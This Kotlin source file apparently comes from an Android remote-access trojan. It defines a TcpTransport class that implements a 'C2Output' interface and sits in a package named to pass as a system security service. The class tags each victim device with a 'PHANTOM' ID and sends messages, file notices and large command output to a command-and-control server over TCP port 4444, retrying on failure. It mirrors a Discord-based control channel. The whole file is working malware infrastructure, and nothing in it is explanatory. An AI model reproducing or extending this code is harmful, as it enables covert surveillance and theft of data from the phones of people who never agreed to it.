package com.android.security.services.transport

import android.content.Context
import android.util.Log
import kotlinx.coroutines.*
import java.io.OutputStreamWriter
import java.io.PrintWriter
import java.net.InetSocketAddress
import java.net.Socket
import java.security.SecureRandom
import com.android.security.services.system.DiscordEmbed
import java.io.OutputStream

class TcpTransport(
    private val context: Context,
    private val host: String = "127.0.0.1",
    private val port: Int = 4444,
    private val scope: CoroutineScope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
) : C2Output {

    companion object {
        private const val TAG = "TcpTransport"
        private const val CONNECT_TIMEOUT = 10000
        private const val READ_TIMEOUT = 10000
        private const val MAX_RETRIES = 3
        private const val PREFIX = "PHANTOM"
    }

    private var deviceId: String = generateDeviceId()
    private var connected = false
    private var lastConnectAttempt = 0L
    private var uptimeStart = System.currentTimeMillis()

    private fun generateDeviceId(): String {
        val random = SecureRandom()
        val chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
        return PREFIX + (1..6).map { chars[random.nextInt(chars.length)] }.joinToString("")
    }

    override fun sendMsg(text: String) {
        scope.launch {
            sendWithRetry(text)
        }
    }

    override fun sendMsgAwait(text: String): String? {
        return runBlocking {
            val ok = sendWithRetry(text)
            if (ok) "${host}:${port}_${System.currentTimeMillis()}" else null
        }
    }

    override fun sendEmbed(content: String, embed: DiscordEmbed) {
        sendMsg("$content\n${embed.title}: ${embed.description}")
    }

    override fun sendFile(text: String, fileName: String, fileBytes: ByteArray) {
        sendMsg("$text | FILE: $fileName (${fileBytes.size} bytes)")
    }

    override fun sendLargeOutput(prefix: String, content: String) {
        val chunks = content.chunked(1900)
        for (chunk in chunks) {
            sendMsg("$prefix\n$chunk")
        }
    }

    override fun editMsg(messageId: String, newText: String) {}
    override fun editEmbed(messageId: String, content: String, embed: DiscordEmbed) {}
    override fun deleteMsg(messageId: String) {}

    override suspend fun sendFileAwait(text: String, fileName: String, fileBytes: ByteArray): String? {
        sendFile(text, fileName, fileBytes)
        return null
    }

    override fun getDeviceSuffix(): String = "[TCP:$deviceId]"
    override fun getUptime(): Long = System.currentTimeMillis() - uptimeStart
    override fun isConnected(): Boolean = connected
    override fun getChannelId(): String? = "$host:$port"

    private suspend fun sendWithRetry(message: String): Boolean {
        var attempt = 0
        while (attempt < MAX_RETRIES) {
            try {
                attempt++
                val socket = Socket()
                socket.connect(InetSocketAddress(host, port), CONNECT_TIMEOUT)
                socket.soTimeout = READ_TIMEOUT

                val payload = buildString {
                    appendLine("DEVICE_ID: $deviceId")
                    appendLine("TIMESTAMP: ${System.currentTimeMillis()}")
                    appendLine("MESSAGE: $message")
                    appendLine("---END---")
                }

                socket.getOutputStream().use { out ->
                    out.write(payload.toByteArray(Charsets.UTF_8))
                    out.flush()
                }

                val ack = socket.getInputStream().bufferedReader().readLine()
                socket.close()
                connected = ack != null
                if (connected) {
                    Log.d(TAG, "Sent to $host:$port (attempt $attempt) ack=$ack")
                    return true
                }
            } catch (e: Exception) {
                Log.w(TAG, "TCP send failed (attempt $attempt/${MAX_RETRIES}): ${e.message}")
                connected = false
                if (attempt < MAX_RETRIES) {
                    delay(1000L * attempt)
                }
            }
        }
        Log.e(TAG, "All TCP send attempts failed")
        return false
    }

    fun setDeviceId(id: String) { deviceId = id }
    fun getDeviceId(): String = deviceId
}
